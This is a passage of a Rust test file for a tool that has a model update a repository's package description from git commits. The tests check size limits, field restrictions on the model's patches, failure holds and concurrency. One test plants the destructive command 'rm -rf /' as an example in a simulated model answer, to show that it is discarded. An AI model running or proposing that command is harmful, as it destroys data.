    write(&d3, "core/lib.rs", "pub fn z() {}\n");
    commit_all(&d3, "Z", NOW - DAY);
    lose(&d3, &git(&d3, &["rev-parse", "HEAD^{tree}"], NOW));
    assert_eq!(
        sturnus_deck::package::behind::behind(&s(&d3), &placed(&rev3), NOW, true),
        json!({"rev": rev3, "known": false})
    );
}

/// The names of the files of a range are read up to `behind::NAMES`: a stretch whose list was cut there is not taken
/// at all (neither the outline nor a model would see the files past it, and an answer that changes nothing would move
/// `rev` over them): the step asks no model, keeps nothing, says why and that the list was cut, and marks the state so
/// that the loop leaves it until `rev` or the head moves. `behind` counts all the files and says that the parts were
/// counted of the first ones.
#[test]
fn a_change_of_more_files_than_are_read_is_not_read_at_all() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    let n = sturnus_deck::package::behind::NAMES + 1;
    for i in 0..n {
        write(&x.d, &format!("docs/many/{i:05}.md"), "x\n");
    }
    commit_all(&x.d, "Many notes", NOW - 2.0 * DAY);
    let b = sturnus_deck::package::behind::behind(&s(&x.d), &x.kept(), NOW, true);
    assert_eq!(
        (&b["files"], &b["loose_n"], &b["cut"]),
        (&json!(n), &json!(n - 1), &json!(true))
    );
    x.model
        .will(r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#);
    let Stepped::Failed(body) = step(&x.pack, &x.m(), x.model.as_ref(), NOW, false).unwrap() else {
        panic!()
    };
    assert_eq!(
        (
            &body["failed"],
            &body["quiet"],
            &body["cut"],
            &body["chars"]
        ),
        (
            &json!(
                "more than 4000 files changed in these commits: the deck does not read a change of that size (a session of the project hands the package in anew)"
            ),
            &json!(false),
            &json!(true),
            &json!([0, 0])
        )
    );
    assert!(x.model.asked().is_empty());
    assert_eq!(x.kept()["about"]["rev"], x.rev);
    assert_eq!(x.events()[0]["body"], body);
    // (the state is marked: the loop leaves it until rev or the head moves)
    let (rev, head, _, why) = x.pack.store.tried("m-proj").unwrap().unwrap();
    assert_eq!((rev, head), (x.rev.clone(), x.head()));
    assert_eq!(why, body["failed"].as_str().unwrap());
    assert_eq!(x.standing().state, "failed");
}

/// What came before a change too large is still read: the stretch is cut shorter, as one whose outline does not fit,
/// and the commit that is too large is refused alone.
#[test]
fn what_came_before_a_change_too_large_is_still_read() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 3.0 * DAY);
    let first = x.head();
    for i in 0..sturnus_deck::package::behind::NAMES + 1 {
        write(&x.d, &format!("docs/many/{i:05}.md"), "x\n");
    }
    commit_all(&x.d, "Many notes", NOW - 2.0 * DAY);
    x.model
        .will(r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#);
    let Stepped::Done(b) = step(&x.pack, &x.m(), x.model.as_ref(), NOW, false).unwrap() else {
        panic!()
    };
    assert_eq!((&b["to"], &b["commits"]), (&json!(first), &json!(1)));
    assert_eq!(x.model.asked().len(), 1);
    assert_eq!(x.kept()["about"]["rev"], first);
    // (the next step is the one too large)
    let Stepped::Failed(b) = step(&x.pack, &x.m(), x.model.as_ref(), NOW, false).unwrap() else {
        panic!()
    };
    assert_eq!((&b["from"], &b["cut"]), (&json!(first), &json!(true)));
    assert_eq!(x.model.asked().len(), 1);
}

/// The model was shown the touched parts whole, and the rest by name: of an untouched part it may change the name
/// only (its sentence was not shown), it may take away only a touched part (and links to or from one), it removes no feature and no
/// issue and puts no list in another order, and of any entry only the format's fields are kept. What these rules held
/// back that would have changed something is named in the step's event. An answer too long is not read.
#[test]
fn the_model_may_rewrite_what_it_was_shown_and_nothing_else() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 2.0 * DAY);
    let head = x.head();
    x.model.will(
        r#"{"format": "sturnus.package.patch/1",
            "parts": {"set": [{"id": "base", "title": "基础层", "does": "路径、文件和别的。", "code": "lib/"},
                              {"id": "db", "title": null},
                              {"id": "core", "does": "回答页面的请求，也做事。", "memo": {"deep": [1, [2, {"x": 3}]]}},
                              {"id": "web", "does": "画页面。"},
                              {"id": "you", "gives": null}],
                      "drop": ["base", "ghost"], "order": ["db", "you"]},
            "links": {"set": [{"from": "core", "to": "base", "kind": "call", "what": "找路径和文件", "extra": 1}],
                      "drop": ["you>web:call"]},
            "features": {"set": [{"id": "f.see", "title": "新名字", "state": "doing", "note": "x"}], "drop": ["f.see"]},
            "issues": {"set": [{"id": "i.slow", "title": "改名了", "state": "closed", "note": "修好了"},
                               {"id": "i.new", "title": "新问题", "kind": "bug", "state": "open", "at": ["core"], "memo": "x"}],
                       "drop": ["i.all"]},
            "unsure": ["web"], "note": "改了一些"}"#,
    );
    let Stepped::Done(b) = step(&x.pack, &x.m(), x.model.as_ref(), NOW, false).unwrap() else {
        panic!()
    };
    assert_eq!(
        b["held"],
        json!([
            "parts.order",
            "parts.drop base",
            "parts[base].does",
            "parts[base].code",
            "parts[db].title",
            "parts[web]",
            "links.drop you>web:call",
            "features.drop f.see",
            "features[f.see].title",
            "issues.drop i.all",
            "issues[i.slow].title",
            "issues[i.slow].note"
        ]),
        "{b}"
    );
    assert_eq!(
        (&b["left"], &b["failed"], &b["unsure"]),
        (&json!([]), &json!(""), &json!(["web"]))
    );
    let mut want = placed(&x.rev);
    want["about"]["rev"] = json!(head);
    want["parts"][4]["title"] = json!("基础层");
    want["parts"][2]["does"] = json!("回答页面的请求，也做事。");
    want["links"][2]["what"] = json!("找路径和文件");
    want["features"][0]["state"] = json!("doing");
    want["issues"][0]["state"] = json!("closed");
    want["issues"].as_array_mut().unwrap().push(
        json!({"id": "i.new", "title": "新问题", "kind": "bug", "state": "open", "at": ["core"]}),
    );
    assert_eq!(x.kept(), want);

    // (more than a dozen held back: so many named, and how many more)
    let mut doc = placed("abc1234");
    doc["issues"] = json!(
        (0..14)
            .map(|i| json!({"id": format!("i{i}"), "title": "x", "kind": "bug", "state": "open"}))
            .collect::<Vec<_>>()
    );
    let drops: Vec<String> = (0..14).map(|i| format!("i{i}")).collect();
    let answer =
        json!({"format": "sturnus.package.patch/1", "issues": {"drop": drops}}).to_string();
    let t = auto::taken(&answer, &doc, &["core".into()]).unwrap();
    let mut held: Vec<String> = (0..11).map(|i| format!("issues.drop i{i}")).collect();
    held.push("… and 3 more".into());
    assert_eq!(t.held, held);
    assert_eq!(
        t.patch,
        json!({"format": "sturnus.package.patch/1", "issues": {}})
    );
    // (and of the keys that are no patch's: as many named, each short)
    let mut odd = serde_json::Map::new();
    odd.insert("format".into(), json!("sturnus.package.patch/1"));
    for i in 0..14 {
        odd.insert(format!("k{i:02}{}", "x".repeat(100)), json!(1));
    }
    let t = auto::taken(&Value::Object(odd).to_string(), &doc, &["core".into()]).unwrap();
    assert_eq!(t.dropped.len(), 12);
    assert_eq!(t.dropped[0], format!("k00{}", "x".repeat(57)));
    assert_eq!(t.dropped[11], "… and 3 more");

    // an answer longer than may be read: not read
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn c() {}\n");
    commit_all(&x.d, "C", NOW - DAY);
    let long = format!("{{\"note\": \"{}\"}}", "很".repeat(auto::ANSWER_MAX));
    x.model.will(&long);
    let Stepped::Failed(b) = step(&x.pack, &x.m(), x.model.as_ref(), NOW, true).unwrap() else {
        panic!()
    };
    assert_eq!(
        b["failed"],
        format!(
            "the answer is too long ({} characters)",
            auto::ANSWER_MAX + 12
        )
    );
}

/// A step whose record cannot be written (a full disk) leaves no trace that a model was asked: the loop holds that
/// matter back for six hours rather than ask the same thing again a minute later, the page says why, and the person's
/// word lets go of the hold and tries.
#[test]
fn a_step_whose_record_cannot_be_written_is_not_asked_again_and_again() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 2.0 * DAY);
    let none = r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#;
    let full = |on: bool| {
        x.book
            .tx(|c| {
                c.execute_batch(if on {
                    "CREATE TRIGGER full BEFORE INSERT ON pk_events BEGIN SELECT RAISE(FAIL, 'database or disk is full'); END;"
                } else {
                    "DROP TRIGGER full;"
                })?;
                Ok(())
            })
            .unwrap();
    };
    full(true);
    x.model.will(none);
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 1);
    let st = x.standing();
    assert_eq!(st.state, "failed");
    assert!(
        st.why.starts_with("the deck could not write its record: ")
            && st.why.contains("database or disk is full"),
        "{}",
        st.why
    );
    // (the next passes ask nothing)
    x.model.will(none);
    x.pack.pass();
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 1);
    // (six hours on, the hold is over)
    x.at(NOW + auto::STOPPED + 60.0);
    assert_eq!(x.standing().state, "due");
    x.at(NOW);
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 2);
    assert_eq!(x.standing().state, "failed");
    // the person's word lets go of it, and tries
    full(false);
    x.model.will(none);
    assert_eq!(x.update(), Ok(()));
    assert_eq!(x.model.asked().len(), 3);
    assert_eq!(x.kept()["about"]["rev"], x.head());
    assert_eq!(x.standing().state, "level");
}

/// A repository whose `core.abbrev` is 4 makes git shorten a commit's name to four characters, which is no `rev` a
/// package's standing is measured by: a step writes seven at least.
#[test]
fn a_step_writes_a_rev_of_seven_characters_whatever_the_repository_abbreviates_to() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    git(&x.d, &["config", "core.abbrev", "4"], NOW);
    write(&x.d, "docs/notes.md", "# Notes\nmore\n");
    commit_all(&x.d, "Notes", NOW - 2.0 * DAY);
    assert!(matches!(
        step(&x.pack, &x.m(), x.model.as_ref(), NOW, false).unwrap(),
        Stepped::Done(_)
    ));
    let rev = x.kept()["about"]["rev"].as_str().unwrap().to_string();
    assert_eq!(rev.len(), 7, "{rev}");
    let b = sturnus_deck::package::behind::behind(&s(&x.d), &x.kept(), NOW, true);
    assert_eq!(
        (&b["known"], &b["commits"], b["head"].as_str().map(str::len)),
        (&json!(true), &json!(0), Some(7))
    );
}

/// A replacement object (`git replace`) makes git read another commit wherever a commit's name is given: the deck's git
/// takes none, so the range a step outlines is the commits that are there.
#[test]
fn a_replacement_object_does_not_make_a_commit_mean_another() {
    let _one = serial();
    let w = world();
    let (d, rev) = repo(&w);
    write(&d, "core/lib.rs", "pub fn a() {}\npub fn real() {}\n");
    commit_all(&d, "Real", NOW - 2.0 * DAY);
    let real = full(&d, "HEAD");
    git(&d, &["checkout", "-q", "-b", "side", &rev], NOW);
    write(&d, "base.rs", "fn other() {}\n");
    commit_all(&d, "Other", NOW - DAY);
    let other = full(&d, "HEAD");
    git(&d, &["checkout", "-q", "main"], NOW);
    git(&d, &["replace", &real, &other], NOW);
    let o = outline_of(&s(&d), &placed(&rev), &full(&d, &rev), &real);
    assert_eq!(
        (o.files, &o.parts),
        (1, &vec!["core".to_string()]),
        "{}",
        o.text
    );
    assert!(o.text.contains("+pub fn real() {}"), "{}", o.text);
}

/// The model set for keeping packages current may be one whose command line runs with tools (`pi`): a repository's
/// text is not given to it, and the step says why.
#[test]
fn a_model_that_runs_with_tools_is_given_no_text_of_a_repository() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    x.set("models", json!({"assist": {"source": "pi", "model": "m1"}}));
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 2.0 * DAY);
    let Stepped::Failed(b) = step(&x.pack, &x.m(), x.model.as_ref(), NOW, true).unwrap() else {
        panic!()
    };
    assert_eq!(
        (&b["failed"], &b["chars"]),
        (
            &json!(
                "the model set for keeping packages current (pi) runs with tools: text of a repository is not given to it"
            ),
            &json!([0, 0])
        )
    );
    assert!(x.model.asked().is_empty());
    assert_eq!(x.kept()["about"]["rev"], x.rev);
    // (another source is asked)
    x.set("models", json!({"assist": {"source": "codex"}}));
    x.model
        .will(r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#);
    assert!(matches!(
        step(&x.pack, &x.m(), x.model.as_ref(), NOW, true).unwrap(),
        Stepped::Done(_)
    ));
    assert_eq!(x.model.asked().len(), 1);
}

// ---------- what the second independent look found ----------

/// A patch laid over a package that someone has just changed may make a fault only because it was laid over the old
/// one (here a link to a part the other hand-in added): it is laid again over what is there now, not refused.
#[test]
fn a_patch_whose_fault_is_only_of_the_package_it_was_first_laid_over_is_laid_again() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    let id = sturnus_matters::Matters::mid("repo", &x.roots.of(&s(&x.d)).unwrap());
    x.book
        .tx(|c| {
            c.execute(
                "UPDATE matters SET id = ?, title = 'Proj' WHERE id = 'm-proj'",
                rusqlite::params![id],
            )?;
            Ok(())
        })
        .unwrap();
    x.pack
        .store
        .put(&id, &placed(&x.rev), "agent", NOW - DAY)
        .unwrap();
    // (between the reading and the writing, another session hands in a part `core.cache` in `core`)
    let once = Arc::new(Mutex::new(true));
    let (store, mid) = (x.pack.store.clone(), id.clone());
    let clock = move || {
        let mut first = once.lock().unwrap();
        if *first {
            *first = false;
            let mut doc = store.get(&mid).unwrap().unwrap().doc;
            doc["parts"].as_array_mut().unwrap().push(json!(
                {"id": "core.cache", "kind": "module", "in": "core", "title": "缓存", "does": "记住答过的。"}));
            assert!(matches!(
                store.put(&mid, &doc, "other", NOW).unwrap(),
                Put::Taken { .. }
            ));
        }
        NOW
    };
    let pack = Pack {
        clock: Arc::new(clock),
        ..x.pack.clone()
    };
    let packs: &dyn api::Packs = &pack;
    let patch = json!({"format": "sturnus.package.patch/1",
                       "links": {"set": [{"from": "web", "to": "core.cache", "kind": "read", "what": "读缓存"}]}});
    assert_eq!(
        packs
            .hand_in(
                json!({"from": "wk-1", "cwd": s(&x.d), "patch": patch})
                    .as_object()
                    .unwrap()
            )
            .unwrap(),
        "the package of Proj was updated: 1 change (links +1)"
    );
    let doc = x.pack.store.get(&id).unwrap().unwrap().doc;
    assert_eq!(doc["parts"][6]["id"], "core.cache");
    assert_eq!(
        doc["links"][4],
        json!({"from": "web", "to": "core.cache", "kind": "read", "what": "读缓存"})
    );
}

/// A step that keeps nothing marks the state it failed at, so that the loop does not try it again by itself: but only
/// while the package is the one it read. A session that handed in the repair while the model answered is not held off
/// the state it just repaired: the step's record is written, the mark is not. A package dropped meanwhile gets nothing.
#[test]
fn a_step_that_fails_does_not_mark_a_state_the_package_has_left() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 2.0 * DAY);
    let model = Meanwhile {
        store: x.pack.store.clone(),
        drop: false,
        answer: "我看不出来。".into(),
        asked: Mutex::new(0),
    };
    // (it is a moved step, with its own reason: nothing marked, and no `daily` run ended by it)
    let Stepped::Moved(b) = step(&x.pack, &x.m(), &model, NOW, false).unwrap() else {
        panic!()
    };
    assert_eq!(b["failed"], "the answer holds no JSON object");
    assert_eq!(x.events()[0]["body"], b);
    assert!(x.pack.store.tried("m-proj").unwrap().is_none());
    assert_eq!(x.standing().state, "due");
    // (the store's own word: as made from another package, the event alone; as made from the one there, the mark)
    let now = x.kept();
    assert!(
        !x.pack
            .store
            .failed(
                "m-proj",
                NOW,
                "sturnus",
                &b,
                &x.rev,
                "abc1234",
                "x",
                &placed(&x.rev)
            )
            .unwrap()
    );
    assert!(x.pack.store.tried("m-proj").unwrap().is_none());
    assert!(
        x.pack
            .store
            .failed("m-proj", NOW, "sturnus", &b, &x.rev, "abc1234", "x", &now)
            .unwrap()
    );
    assert!(x.pack.store.tried("m-proj").unwrap().is_some());

    // a package dropped while the model answered: no record, no mark
    let model = Meanwhile {
        drop: true,
        ..model
    };
    x.pack.store.put("m-proj", &x.kept(), "agent", NOW).unwrap();
    let n = x.events().len();
    assert!(matches!(
        step(&x.pack, &x.m(), &model, NOW, true).unwrap(),
        Stepped::Moved(_)
    ));
    let ev = x.events();
    assert_eq!((ev.len(), ev[0]["kind"].as_str()), (n + 1, Some("drop")));
    assert!(x.pack.store.tried("m-proj").unwrap().is_none());
}

/// A step whose package was changed while it was under way does not end a `daily` run: what was handed in may have left
/// the package still behind, and the run goes on with the next step the same day.
#[test]
fn a_step_whose_package_moved_does_not_end_a_daily_run() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    x.set("pack_auto", json!("daily"));
    let none = r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#;
    let (start, hour) = auto::day_of(NOW + 3.0 * DAY);
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", start - DAY);
    x.at(hour + 60.0);
    assert_eq!(x.standing().state, "due");
    // (the first step of the day: a session hands in while the model answers)
    let meanwhile = Pack {
        model: Arc::new(Meanwhile {
            store: x.pack.store.clone(),
            drop: false,
            answer: none.into(),
            asked: Mutex::new(0),
        }),
        ..x.pack.clone()
    };
    meanwhile.pass();
    assert_eq!(x.events()[0]["body"]["failed"], auto::MOVED);
    // (the run goes on: the package is still behind, and taken the same day)
    assert!(x.pack.runs.lock().unwrap().contains_key("m-proj"));
    assert_eq!(x.standing().state, "due");
    x.model.will(none);
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 1);
    assert_eq!(x.standing().state, "level");
}

/// Nor does a step that failed while its package was changed under it: the failure is of a package that is no longer
/// there, nothing is marked, and the run goes on the same day.
#[test]
fn a_step_that_failed_while_its_package_moved_does_not_end_a_daily_run() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    x.set("pack_auto", json!("daily"));
    let (start, hour) = auto::day_of(NOW + 3.0 * DAY);
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", start - DAY);
    x.at(hour + 60.0);
    assert_eq!(x.standing().state, "due");
    let meanwhile = Pack {
        model: Arc::new(Meanwhile {
            store: x.pack.store.clone(),
            drop: false,
            answer: "我看不出来。".into(),
            asked: Mutex::new(0),
        }),
        ..x.pack.clone()
    };
    meanwhile.pass();
    assert_eq!(
        x.events()[0]["body"]["failed"],
        "the answer holds no JSON object"
    );
    assert!(x.pack.store.tried("m-proj").unwrap().is_none());
    assert!(x.pack.runs.lock().unwrap().contains_key("m-proj"));
    assert_eq!(x.standing().state, "due");
}

/// The day's count is read from the record, and a step whose event could not be written (a full disk), or was not
/// written because the package was gone when the model had answered, is in no record: the deck remembers in its memory
/// when it asked a model, and the day's count is the greater of the two.
#[test]
fn the_day_s_count_holds_when_the_record_cannot_be_written() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    x.set("pack_per_day", json!(1));
    let none = r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#;
    let (start, _) = auto::day_of(NOW + 3.0 * DAY);
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", start - DAY);
    x.book
        .tx(|c| {
            c.execute_batch(
                "CREATE TRIGGER full BEFORE INSERT ON pk_events BEGIN SELECT RAISE(FAIL, 'database or disk is full'); END;",
            )?;
            Ok(())
        })
        .unwrap();
    x.at(start + 3600.0);
    x.model.will(none);
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 1);
    assert_eq!(x.pack.today("m-proj", start + 3600.0).unwrap(), 1);
    // (the six hours' hold over, the day's one step is spent: no model is asked again today)
    x.at(start + 3600.0 + auto::STOPPED + 60.0);
    let st = x.standing();
    assert_eq!((st.today, st.state), (1, "spent"));
    x.model.will(none);
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 1);
    // (the next day, the count begins again)
    assert_eq!(x.pack.today("m-proj", start + DAY + 3600.0).unwrap(), 0);

    // a package dropped while the model answered: no record, and the asking counted
    x.book
        .tx(|c| {
            c.execute_batch("DROP TRIGGER full;")?;
            Ok(())
        })
        .unwrap();
    let w2 = world();
    let y = set_up(&w2);
    write(&y.d, "core/lib.rs", "pub fn a() {}\npub fn c() {}\n");
    commit_all(&y.d, "C", NOW - 2.0 * DAY);
    let model = Meanwhile {
        store: y.pack.store.clone(),
        drop: true,
        answer: none.into(),
        asked: Mutex::new(0),
    };
    assert!(matches!(
        step(&y.pack, &y.m(), &model, NOW, false).unwrap(),
        Stepped::Moved(_)
    ));
    assert_eq!(
        y.pack.store.events_of("m-proj", "auto", 0.0).unwrap().len(),
        0
    );
    assert_eq!(y.pack.today("m-proj", NOW).unwrap(), 1);
}

/// The settings are read once for the model a step asks: the model whose source was checked is the one given to the
/// asking, so that a setting changed in between does not send the repository's text to a model that was not checked.
#[test]
fn the_model_asked_is_the_model_that_was_checked() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    x.set(
        "models",
        json!({"assist": {"source": "codex", "model": "m1"}}),
    );
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 2.0 * DAY);
    x.model
        .will(r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#);
    assert!(matches!(
        step(&x.pack, &x.m(), x.model.as_ref(), NOW, true).unwrap(),
        Stepped::Done(_)
    ));
    let told = x.model.told.lock().unwrap().clone();
    assert_eq!(told.len(), 1);
    let m = told[0].clone().expect("the model it is to be");
    assert_eq!(
        (m.get("source"), m.get("model")),
        (Some(&json!("codex")), Some(&json!("m1")))
    );
    assert_eq!(
        Some(m),
        sturnus_deck::config::model_for(&x.cfg.all(), "assist")
    );
}

/// The model sees the touched parts whole, the rest by name, and of links, features and issues those that name the
/// touched parts, with some of their fields: what it was not shown it does not change, and of what it was shown only
/// what it was shown. A part it names not sure is not taken away either. Every value is of the kind its field is. A
/// new item's id is as the format says. An interface keeps its example wherever in the package it now stands. What
/// these rules held back is named.
#[test]
fn of_an_answer_only_what_the_model_was_shown_is_taken_and_only_of_its_kind() {
    let mut doc = placed("abc1234");
    doc["features"]
        .as_array_mut()
        .unwrap()
        .push(json!({"id": "f.web", "title": "画图", "does": "画出来。", "by": ["web"], "state": "doing"}));
    let touched: Vec<String> = ["core", "base", "core.rules"].map(String::from).to_vec();
    let answer = r#"{"format": "sturnus.package.patch/1",
        "parts": {"set": [{"id": "core", "layer": 5, "gives": [{"id": "core.new", "name": "n", "form": "call", "sig": ["x"], "does": "y"}]},
                          {"id": "db", "does": {"x": 1}},
                          {"id": "Bad Part", "kind": "module", "in": "core", "title": "坏", "does": "坏的。"}],
                  "drop": ["core.rules"]},
        "links": {"set": [{"id": "you>web:call", "what": "看"},
                          {"id": "web>core:call", "what": "取"}]},
        "features": {"set": [{"id": "f.web", "state": "done"},
                             {"id": "f.see", "title": "新名字", "state": "doing", "by": ["core"]}]},
        "issues": {"set": [{"id": "i.web", "state": "closed"},
                           {"id": "i.slow", "state": "closed", "note": "修好了", "at": "core"},
                           {"id": "i.all", "state": "closed", "at": ["base"]},
                           {"id": "Bad", "title": "x", "kind": "bug", "state": "open"}]},
        "unsure": ["core.rules"], "note": "x"}"#;
    let t = auto::taken(answer, &doc, &touched).unwrap();
    assert_eq!(
        t.held,
        [
            "parts.drop core.rules",
            "parts[core].layer",
            "parts[core].gives",
            "parts[db].does",
            "parts[Bad Part]",
            "links[you>web:call]",
            "features[f.web]",
            "features[f.see].title",
            "issues[i.web]",
            "issues[i.slow].at",
            "issues[i.slow].note",
            "issues[Bad]"
        ]
    );
    assert_eq!(
        t.patch,
        json!({"format": "sturnus.package.patch/1",
               "parts": {"set": [{"id": "core"}, {"id": "db"}]},
               "links": {"set": [{"id": "web>core:call", "what": "取"}]},
               "features": {"set": [{"id": "f.see", "state": "doing", "by": ["core"]}]},
               "issues": {"set": [{"id": "i.slow", "state": "closed"}, {"id": "i.all", "state": "closed", "at": ["base"]}]},
               "unsure": ["core.rules"], "note": "x"})
    );
    // (what is left is a patch the package takes whole)
    let mut p = t.patch.clone();
    p["rev"] = json!("abc1234");
    let made = sturnus_package::apply(&doc, &p).unwrap();
    assert_eq!(sturnus_package::check(&made).0, Vec::<String>::new());

    // an interface moved from one touched part to another keeps its example; a new one gets none
    let moved = r#"{"format": "sturnus.package.patch/1",
        "parts": {"set": [{"id": "core", "gives": []},
                          {"id": "base", "gives": [{"id": "core.state", "name": "GET /api/state", "form": "http", "sig": "→ JSON", "does": "页面的状态。", "eg": "rm -rf /"},
                                                   {"id": "base.new", "name": "n", "form": "call", "sig": "x", "does": "y", "eg": "curl x"}]}]}}"#;
    let t = auto::taken(moved, &doc, &touched).unwrap();
    assert_eq!(t.held, Vec::<String>::new());
    assert_eq!(
        t.patch["parts"]["set"][1]["gives"],
        json!([{"id": "core.state", "name": "GET /api/state", "form": "http", "sig": "→ JSON", "does": "页面的状态。",
                "eg": "curl -s 127.0.0.1:7000/api/state"},
               {"id": "base.new", "name": "n", "form": "call", "sig": "x", "does": "y"}])
    );
}

/// `numstat` names a renamed file by its new name and keeps the old one: a part's file moved out of it (here under
/// `tests/`) still touches that part, asks the model, and its line in the outline says both names.
#[test]
fn a_file_moved_out_of_a_part_still_touches_that_part() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    std::fs::create_dir_all(x.d.join("tests")).unwrap();
    git(&x.d, &["mv", "core/rules/one.rs", "tests/one.rs"], NOW);
    commit_all(&x.d, "The rules are tests now", NOW - 2.0 * DAY);
    let o = outline_of(&s(&x.d), &x.kept(), &full(&x.d, &x.rev), "HEAD");
    assert_eq!(
        (o.files, &o.parts, o.matters),
        (1, &vec!["core.rules".to_string()], true)
    );
    assert!(
        o.text
            .lines()
            .any(|l| l == "core/rules/one.rs → tests/one.rs  +0 -0  core.rules → no part"),
        "{}",
        o.text
    );
    x.model
        .will(r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#);
    let Stepped::Done(b) = step(&x.pack, &x.m(), x.model.as_ref(), NOW, false).unwrap() else {
        panic!()
    };
    assert_eq!(
        (&b["quiet"], &b["parts"]),
        (&json!(false), &json!(["core.rules"]))
    );
    assert_eq!(x.model.asked().len(), 1);
    // (a file moved from a part to another: both are touched, and both said)
    let before = full(&x.d, "HEAD");
    git(&x.d, &["mv", "base.rs", "core/base.rs"], NOW);
    commit_all(&x.d, "Base goes into core", NOW - DAY);
    let o = outline_of(&s(&x.d), &x.kept(), &before, "HEAD");
    assert_eq!(o.parts, ["core", "base"].map(String::from).to_vec());
    assert!(
        o.text
            .lines()
            .any(|l| l == "base.rs → core/base.rs  +0 -0  base → core"),
        "{}",
        o.text
    );
}

/// Not known is not level: when how far a package is behind cannot be told (its `rev` is no commit of the repository),
/// its standing is `unknown`, the loop takes no step for it and does not end a `daily` run, and the list's row says
/// `behind: null`, not 0.
#[test]
fn not_known_is_not_level() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    x.pack
        .store
        .put("m-proj", &placed("abcdef1"), "agent", NOW)
        .unwrap();
    let st = x.standing();
    assert_eq!((st.state, st.why.as_str()), ("unknown", ""));
    // (a step that reads the same says so, and not that nothing is behind)
    assert_eq!(
        step(&x.pack, &x.m(), x.model.as_ref(), NOW, true).unwrap(),
        Stepped::Unknown
    );
    x.set("pack_auto", json!("daily"));
    let (start, _) = auto::day_of(NOW);
    x.pack.runs.lock().unwrap().insert("m-proj".into(), start);
    x.pack.pass();
    assert!(x.model.asked().is_empty());
    assert!(x.pack.runs.lock().unwrap().contains_key("m-proj"));
    let rows = x.pack.packs_view().unwrap()["rows"].clone();
    assert_eq!(
        (&rows[0]["id"], &rows[0]["behind"]),
        (&json!("m-proj"), &Value::Null)
    );
    // (one that is known says its count)
    x.pack
        .store
        .put("m-proj", &placed(&x.rev), "agent", NOW)
        .unwrap();
    assert_eq!(x.pack.packs_view().unwrap()["rows"][0]["behind"], 0);
}
